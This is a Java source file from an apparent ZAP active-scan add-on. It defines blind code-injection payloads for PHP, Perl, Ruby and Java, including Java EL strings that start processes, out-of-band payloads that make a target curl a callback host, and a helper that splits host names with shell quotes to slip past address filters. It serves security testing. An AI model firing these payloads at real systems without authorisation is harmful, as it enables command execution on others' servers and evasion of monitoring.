/*
 * CrimsonRules - Additional Active Scan Rules for ZAP.
 *
 * Renico Koen / Crimson Wall / 2026
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package com.crimsonwall.crimsonrules.support;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

/**
 * Language-specific blind code-injection payloads. Generic shell metacharacter timing payloads are
 * intentionally omitted because ZAP's CommandInjectionTimingScanRule already covers them; these
 * payloads target interpreter APIs that do not require shell metacharacters.
 */
public final class BlindCodeInjectionSupport {

    public record Payload(String language, String template) {
        public String render(int seconds) {
            return template.replace("{S}", Integer.toString(seconds));
        }
    }

    /** An out-of-band (OOB) confirmation payload. {H} is the callback host. */
    public record OobPayload(String language, String template) {
        public String render(String host) {
            return template.replace("{H}", splitForShell(host));
        }

        /**
         * Puts an empty shell string into each part of the host name. Only a shell removes it.
         * An application that finds plain addresses in text thus does not get the complete host.
         * Double quotes are safe in the single quotes of the PHP forms.
         */
        private static String splitForShell(String host) {
            String[] labels = host.split("\\.", -1);
            for (int i = 0; i < labels.length; i++) {
                if (!labels[i].isEmpty()) {
                    labels[i] = labels[i].charAt(0) + "\"\"" + labels[i].substring(1);
                }
            }
            return String.join(".", labels);
        }
    }

    private static final List<Payload> PAYLOADS =
            List.of(
                    new Payload("php", "';system('sleep {S}');//"),
                    new Payload("php", "\";system('sleep {S}');//"),
                    new Payload("php", "system('sleep {S}')"),
                    new Payload("perl", "|sleep {S}"),
                    new Payload("perl", "/bin/sleep {S}|"),
                    new Payload("ruby", "|sleep {S}"),
                    new Payload(
                            "ruby",
                            "|sleep {S} & ping -n {S} localhost & ping -c {S} localhost"),
                    new Payload(
                            "java",
                            "${(new java.io.BufferedReader(new java.io.InputStreamReader(((new java.lang.ProcessBuilder(new java.lang.String[]{\"sleep\",\"{S}\"})).start()).getInputStream()))).readLine()}"),
                    new Payload(
                            "java",
                            "${''.getClass().forName('java.lang.Thread').sleep({S}000)}"));

    // Out-of-band (OOB) confirmation payloads. Java is skipped: a correct EL network-fetch
    // payload is fragile and not worth the added complexity for this rule.
    private static final List<OobPayload> OOB_PAYLOADS =
            List.of(
                    new OobPayload("php", "';system('curl -s http://{H}/');//"),
                    new OobPayload("php", "\";system('curl -s http://{H}/');//"),
                    new OobPayload("php", "system('curl -s http://{H}/')"),
                    new OobPayload("perl", "|curl -s http://{H}/"),
                    new OobPayload("ruby", "|curl -s http://{H}/"));

    private BlindCodeInjectionSupport() {}

    public static List<Payload> payloadsFor(String path) {
        return filterByLanguage(PAYLOADS, path, Payload::language);
    }

    /** Out-of-band confirmation payloads for the languages matching the path. */
    public static List<OobPayload> oobPayloadsFor(String path) {
        return filterByLanguage(OOB_PAYLOADS, path, OobPayload::language);
    }

    /** Keeps only the payloads whose language matches the path extension. */
    private static <T> List<T> filterByLanguage(
            List<T> all, String path, java.util.function.Function<T, String> languageOf) {
        String ext = extension(path);
        List<String> langs = languagesForExtension(ext);
        List<T> out = new ArrayList<>();
        for (T item : all) {
            if (langs.isEmpty() || langs.contains(languageOf.apply(item))) {
                out.add(item);
            }
        }
        if (out.isEmpty()) {
            out.addAll(all);
        }
        return out;
    }

    public static String extension(String path) {
        if (path == null) {
            return "";
        }
        String clean = path;
        int semi = clean.indexOf(';');
        if (semi >= 0) {
            clean = clean.substring(0, semi);
        }
        int slash = clean.lastIndexOf('/');
        int dot = clean.lastIndexOf('.');
        if (dot > slash && dot >= 0) {
            return clean.substring(dot + 1).toLowerCase(Locale.ROOT);
        }
        return "";
    }

    public static List<String> languagesForExtension(String ext) {
        return switch (ext == null ? "" : ext.toLowerCase(Locale.ROOT)) {
            case "php", "php3", "php4", "php5", "phtml" -> List.of("php");
            case "pl", "pm", "cgi" -> List.of("perl");
            case "rb", "erb" -> List.of("ruby");
            case "jsp", "jspx", "do", "action", "java" -> List.of("java");
            case "asp", "aspx", "ashx", "asmx" -> List.of();
            default -> List.of();
        };
    }

    public static boolean looksDelayed(long attackMillis, long controlMillis, int sleepSeconds) {
        long target = sleepSeconds * 1000L;
        long margin = Math.min(1000L, Math.max(250L, target / 4L));
        return attackMillis >= target - margin && controlMillis + (target - margin) < attackMillis;
    }
}
